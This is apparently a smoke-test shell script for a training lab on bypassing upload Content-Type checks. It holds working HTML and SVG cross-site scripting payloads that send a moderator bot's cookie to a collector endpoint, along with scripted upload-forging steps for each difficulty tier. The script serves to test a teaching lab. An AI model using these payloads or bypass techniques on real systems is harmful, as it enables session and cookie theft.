# Smoke test for lab 13 — Content-Type Bypass. Sourced by labs/smoke-test.sh.
#
# Exploit: bypass the upload type check to store ACTIVE content (HTML or SVG), then have the
# moderator bot open it at /u/:id in real Chromium; the payload beacons document.cookie (the
# flag) to /collect, read back from /api/collected. low/medium/high must capture the flag;
# impossible must capture nothing.
SMOKE_CASES="low:flag medium:flag high:flag impossible:noflag"
# Negatives: a weaker technique at a stronger tier must be BLOCKED (upload rejected → no flag).
#   medium: the low technique (a plain text/html upload) fails the image/* Content-Type check.
#   high:   the medium technique (forging the Content-Type on a non-image body) fails byte analysis.
SMOKE_NEG="medium high"

JAR="/tmp/zaplab13_jar_$$"
_flag() { grep -oE 'FLAG\{[^}]+\}' | head -1; }

# Payloads (the beacon exfiltrates the moderator's cookie to /collect).
HTML_XSS='<script>new Image().src="/collect?c="+encodeURIComponent(document.cookie)</script>'
SVG_XSS='<svg xmlns="http://www.w3.org/2000/svg"><script>new Image().src="/collect?c="+encodeURIComponent(document.cookie)</script></svg>'

_login_demo() { # base_url
  curl -s -c "$JAR" -o /dev/null -X POST "$1/api/login" \
    -H 'content-type: application/json' --data '{"username":"demo","password":"demo123"}'
}

# Upload a body with a chosen filename + claimed Content-Type; echo the JSON response.
_up() { # base_url filename claimed_ct body
  local tmp; tmp="$(mktemp)"; printf '%s' "$4" > "$tmp"
  curl -s -b "$JAR" -H "content-type: $3" --data-binary "@$tmp" "$1/api/upload?filename=$2"
  rm -f "$tmp"
}

# Upload → (if accepted) report to the moderator bot → poll /collect for the exfiltrated flag.
_run() { # base_url filename claimed_ct body
  local B="$1" resp id out f
  resp="$(_up "$B" "$2" "$3" "$4")"
  id="$(printf '%s' "$resp" | grep -oE '"id":"[a-f0-9]+"' | head -1 | cut -d'"' -f4)"
  [ -z "$id" ] && return 0   # upload rejected (a blocked negative) — nothing to capture
  curl -s -b "$JAR" -H 'content-type: application/json' --data "{\"id\":\"$id\"}" "$B/api/report" >/dev/null
  for _ in $(seq 1 25); do
    out="$(curl -s -b "$JAR" "$B/api/collected")"
    f="$(printf '%s' "$out" | _flag)"
    [ -n "$f" ] && { printf '%s\n' "$f"; return 0; }
    sleep 0.4
  done
}

smoke_solve() { # base_url level
  local B="$1" level="$2"
  _login_demo "$B"
  case "$level" in
    low)         _run "$B" 'x.html' 'text/html'      "$HTML_XSS" ;;   # no check → HTML page runs
    medium|high) _run "$B" 'x.svg'  'image/svg+xml'  "$SVG_XSS"  ;;   # SVG is a valid image AND active
    impossible)  _run "$B" 'x.svg'  'image/svg+xml'  "$SVG_XSS"  ;;   # rejected (raster only) → no flag
  esac
}

smoke_block() { # base_url level  — a weaker technique that MUST be blocked at this tier
  local B="$1" level="$2"
  _login_demo "$B"
  case "$level" in
    medium) _run "$B" 'x.html' 'text/html'     "$HTML_XSS" ;;   # low technique → not image/* → rejected
    high)   _run "$B" 'x.svg'  'image/svg+xml' "$HTML_XSS" ;;   # forge the header on an HTML body → byte analysis rejects
  esac
}
